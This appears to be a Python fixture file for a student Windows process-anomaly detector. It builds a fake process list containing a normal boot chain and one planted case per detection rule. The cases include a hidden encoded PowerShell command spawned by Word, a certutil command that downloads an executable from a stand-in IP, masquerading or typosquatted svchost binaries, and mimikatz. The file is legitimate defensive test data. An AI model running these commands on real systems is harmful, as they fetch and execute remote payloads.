"""
demo_data.py

A simulated Windows process snapshot used by `python main.py --demo` and by the
test-suite. It contains a normal boot chain plus one example of every detection
so the whole pipeline (and the reports/screenshots for the project) can be
demonstrated on any machine, including non-Windows development boxes.
"""

from core.process_scanner import ProcessInfo

S32 = r"C:\Windows\System32"
T0 = "2026-12-14T08:00:00"


def _p(pid, ppid, name, path, t="2026-12-14T09:00:00", cmd="", user="DESKTOP\\student", sig="valid"):
    return ProcessInfo(pid=pid, ppid=ppid, name=name.lower(), exe_path=path, cmdline=cmd or path,
                       username=user, create_time=t, signature=sig)


def demo_processes() -> list[ProcessInfo]:
    sysu = "NT AUTHORITY\\SYSTEM"
    return [
        # ---- normal boot chain (should produce NO findings)
        _p(4, 0, "System", "", T0, user=sysu),
        _p(100, 4, "smss.exe", rf"{S32}\smss.exe", T0, user=sysu),
        _p(200, 100, "wininit.exe", rf"{S32}\wininit.exe", T0, user=sysu),
        _p(300, 200, "services.exe", rf"{S32}\services.exe", T0, user=sysu),
        _p(310, 200, "lsass.exe", rf"{S32}\lsass.exe", T0, user=sysu),
        _p(400, 300, "svchost.exe", rf"{S32}\svchost.exe", T0, cmd=rf"{S32}\svchost.exe -k netsvcs", user=sysu),
        _p(1000, 999, "explorer.exe", r"C:\Windows\explorer.exe", "2026-12-14T08:05:00"),
        _p(1100, 1000, "chrome.exe", r"C:\Program Files\Google\Chrome\Application\chrome.exe"),

        # ---- Office macro: winword -> powershell (direct pair)
        _p(2000, 1000, "WINWORD.EXE", r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", "2026-12-14T09:10:00"),
        _p(2010, 2000, "powershell.exe", rf"{S32}\WindowsPowerShell\v1.0\powershell.exe", "2026-12-14T09:10:05",
           cmd="powershell.exe -nop -w hidden -enc SQBFAFgA..."),
        # ---- multi-hop: winword -> cmd -> certutil (pair for cmd, ancestry for certutil)
        _p(2020, 2000, "cmd.exe", rf"{S32}\cmd.exe", "2026-12-14T09:10:07"),
        _p(2030, 2020, "certutil.exe", rf"{S32}\certutil.exe", "2026-12-14T09:10:08",
           cmd="certutil -urlcache -split -f http://203.0.113.5/p.exe p.exe"),

        # ---- masquerading svchost running from Temp (+ suspicious path, unsigned, unexpected parent)
        _p(3000, 1000, "svchost.exe", r"C:\Users\student\AppData\Local\Temp\svchost.exe", "2026-12-14T09:20:00", sig="unsigned"),
        # ---- typosquat
        _p(3100, 1000, "scvhost.exe", r"C:\Users\student\AppData\Roaming\scvhost.exe", "2026-12-14T09:21:00", sig="unsigned"),
        # ---- blacklisted tool
        _p(3200, 1000, "mimikatz.exe", r"C:\Users\student\Desktop\mimikatz.exe", "2026-12-14T09:22:00", sig="unsigned"),
        # ---- lsass spawning a child (injection sign)
        _p(3300, 310, "cmd.exe", rf"{S32}\cmd.exe", "2026-12-14T09:23:00", user=sysu),
        # ---- orphaned PowerShell launched by a dropper that already exited
        _p(3400, 7777, "powershell.exe", rf"{S32}\WindowsPowerShell\v1.0\powershell.exe", "2026-12-14T09:24:00"),
        # ---- unknown tool from Downloads with a tampered signature
        _p(3500, 1000, "updater.exe", r"C:\Users\student\Downloads\updater.exe", "2026-12-14T09:25:00", sig="invalid"),
        # ---- PID reuse: pid 5000's recorded parent (4999) started AFTER it, so it is not the real parent
        _p(4999, 1000, "notepad.exe", rf"{S32}\notepad.exe", "2026-12-14T09:40:00"),
        _p(5000, 4999, "conhost.exe", rf"{S32}\conhost.exe", "2026-12-14T09:30:00"),
    ]